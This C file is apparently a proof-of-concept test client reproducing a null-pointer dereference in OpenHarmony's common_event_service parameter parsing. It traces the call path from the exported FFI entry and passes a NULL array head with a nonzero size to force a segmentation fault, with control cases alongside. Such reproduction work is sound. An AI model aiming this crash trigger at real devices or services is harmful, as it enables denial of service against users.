/* Malformed-input client for the OpenHarmony common_event_service CJ FFI
 * parameter parse.
 *
 * Case: comevent_cj_setdataparameters_null_head (CWE-476)
 * Source: base/notification/common_event_service/interfaces/kits/cj/src/
 *         parameter_parse.cpp SetDataParameters (L160-...)
 *           for (int i = 0; i < parameters.size; i++) {
 *               auto head = parameters.head + i;
 *               auto key = std::string(head->key);   // head never checked
 *               ...
 * CArrParameters is a CJ struct {CParameters *head; int64_t size;} filled by
 * the caller (CommonEventPublishDataBycj.parameters). Passing {head=NULL,
 * size>0} makes parameters.head + i a small address and head->key dereferences
 * it. Reachable from the exported entry:
 *   CJ_PublishEventWithData(event, userId, options)   (common_event_manager_ffi.cpp:504)
 *     -> CommonEventManagerImpl::PublishEventWithData  (only checks size != 0)
 *     -> SetDataParameters(options.parameters, wantP)
 *
 * This client dlopens the rebuilt library (the CJ FFI library for
 * common_event_service is not produced by this tree's build) and calls the
 * harness shim wt_ce_set_data_parameters(head, size), which forwards to OH's
 * real SetDataParameters with a real AAFwk::WantParams.
 *
 *   ./poc_comevent <libce_parse_rt.so> trigger|control|control0
 *     trigger  : head=NULL, size=1  -> expect SIGSEGV
 *     control  : valid one-element array -> normal return
 *     control0 : head=NULL, size=0  -> loop not entered, normal return
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    int8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParametersStub;

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control|control0\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int (*set_params)(void *, long long) = (int (*)(void *, long long))dlsym(lib, "wt_ce_set_data_parameters");
    if (!set_params) {
        fprintf(stderr, "missing wt_ce_set_data_parameters\n");
        return 4;
    }

    static int32_t ival = 7;
    static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
    void *head = &one;
    long long size = 1;
    if (!strcmp(argv[2], "trigger")) {
        head = NULL;
    } else if (!strcmp(argv[2], "control0")) {
        head = NULL;
        size = 0;
    }
    printf("case=comevent_setdataparameters_%s head=%s size=%lld\n", argv[2],
           head ? "valid" : "NULL", size);
    fflush(stdout);

    int rc = set_params(head, size);
    printf("case=comevent_setdataparameters_%s returned=%d\n", argv[2], rc);
    return 0;
}
